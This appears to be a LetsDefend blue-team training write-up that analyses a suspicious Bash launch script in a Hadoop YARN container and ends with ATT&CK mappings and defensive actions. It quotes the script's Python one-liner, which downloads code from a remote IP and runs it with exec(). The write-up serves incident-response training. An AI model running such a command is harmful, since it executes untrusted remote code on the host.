# LetsDefend Bash Script Analysis

## Overview

This investigation focused on analysing a suspicious Bash launch script associated with a Hadoop YARN cluster used for large-scale data processing.

The objective was to understand the script's execution flow, identify relevant environment variables, inspect its file operations, and determine whether it downloaded and executed additional code from a remote server.

## Investigation Objectives

- Identify the script's logging configuration.
- Examine Hadoop and YARN environment variables.
- Identify commands executed by the Bash script.
- Investigate the script's file-copy and directory-listing operations.
- Identify external network communication.
- Determine whether the script downloaded and executed a remote payload.

## Evidence and Findings

### 1. Standard Output Log

The script configured its standard output log at:

```text
/root/apps/hadoop-3.2.2/logs/userlogs/application_1617763119642_4002/container_1617763119642_4002_01_000001/prelaunch.out
```

This location is relevant when reviewing the application's execution history and troubleshooting unexpected behaviour.

### 2. Java Environment Configuration

The environment variable used to specify the Java installation directory was:

```text
JAVA_HOME
```

This variable is commonly used by Hadoop components and other Java-based applications to locate the Java runtime.

### 3. Hadoop YARN HTTP Port

The value configured for `NM_HTTP_PORT` was:

```text
8042
```

This is associated with the Hadoop YARN NodeManager web interface.

### 4. Local Directory Configuration

The `LOCAL_DIRS` environment variable was set to:

```text
/root/apps/hadoopdata/nm-local-dir/usercache/dr.who/appcache/application_1617763119642_4002
```

This directory is associated with YARN's local application and container data.

### 5. Remote Code Execution

The most suspicious command was located at the end of the script:

```bash
python -c 'import urllib;exec(urllib.urlopen("http://209.141.40.190/d.py").read())'
```

This command:

1. Starts a Python interpreter.
2. Retrieves content from a remote HTTP server.
3. Reads the response directly.
4. Passes the retrieved content to `exec()` for execution.

This is a significant security concern because code is executed directly from a remote source without first being saved for inspection.

**Remote IP address:**

```text
209.141.40.190
```

**Remote resource:**

```text
http://209.141.40.190/d.py
```

The command indicates an attempt to retrieve and execute external Python code. The script alone does not establish what the downloaded payload ultimately did.

### 6. File Operations

The Bash command used to create a copy of the launch script was:

```bash
cp
```

The command used to list directory contents was:

```bash
ls -l
```

These commands are not inherently malicious, but their purpose and surrounding execution context should be considered during an investigation.

## Key Findings Summary

| Investigation Item | Finding |
|---|---|
| Standard output log | `prelaunch.out` |
| Java environment variable | `JAVA_HOME` |
| YARN HTTP port | `8042` |
| Local directory variable | `LOCAL_DIRS` |
| Script-copy command | `cp` |
| Directory-listing command | `ls -l` |
| Remote IP address | `209.141.40.190` |
| Remote script | `d.py` |
| Suspicious execution method | Python `urllib` with `exec()` |

## Security Assessment

<escape>**Assessment: Suspicious  remote code execution behaviour identified.**</escape>

The strongest indicator was the Python one-liner that retrieved code from an external IP address and immediately executed it.

This behaviour creates a risk of arbitrary code execution and makes it difficult to inspect the payload before execution.

The surrounding Hadoop and YARN configuration provides context for where the script ran, while the remote retrieval command warrants further investigation.

## MITRE ATT&CK Mapping

| Technique | Description | Relevance |
|---|---|---|
| T1059.004 | Unix Shell | Bash script execution |
| T1059.006 | Python | Python interpreter used to execute retrieved code |
| T1105 | Ingress Tool Transfer | Retrieval of an external script |
| T1059 | Command and Scripting Interpreter | Execution through command interpreters |

*These mappings describe the observed behaviour. They do not independently prove the payload's final actions or impact.*

## Recommended Defensive Actions

1. Investigate outbound connections to `209.141.40.190`.
2. Review Hadoop YARN container logs for related execution activity.
3. Preserve the downloaded `d.py` payload if it can be recovered safely.
4. Analyse downloaded scripts in an isolated environment.
5. Monitor for Python commands that retrieve remote content and execute it dynamically.
6. Restrict unnecessary outbound network access from Hadoop worker nodes.
7. Review the permissions and execution context of Hadoop service accounts.
8. Establish alerts for unexpected external connections from YARN containers.

## Skills Demonstrated

- Bash script analysis
- Linux command-line investigation
- Hadoop and YARN environment analysis
- Environment variable identification
- Suspicious command detection
- Python execution analysis
- Network indicator identification
- Remote payload investigation
- MITRE ATT&CK mapping
- SOC incident documentation

## Conclusion

I analysed a suspicious Bash launch script associated with a Hadoop YARN environment and identified an embedded Python command that retrieved and executed code from a remote server.

The investigation highlighted the importance of examining script execution flow, environment configuration, file operations, and outbound network activity when investigating potentially compromised Linux-based systems.

**Status:** Completed

**Platform:** LetsDefend

**Environment:** Simulated SOC investigation

**Purpose:** SOC Analyst Tier 1 and Blue Team practice.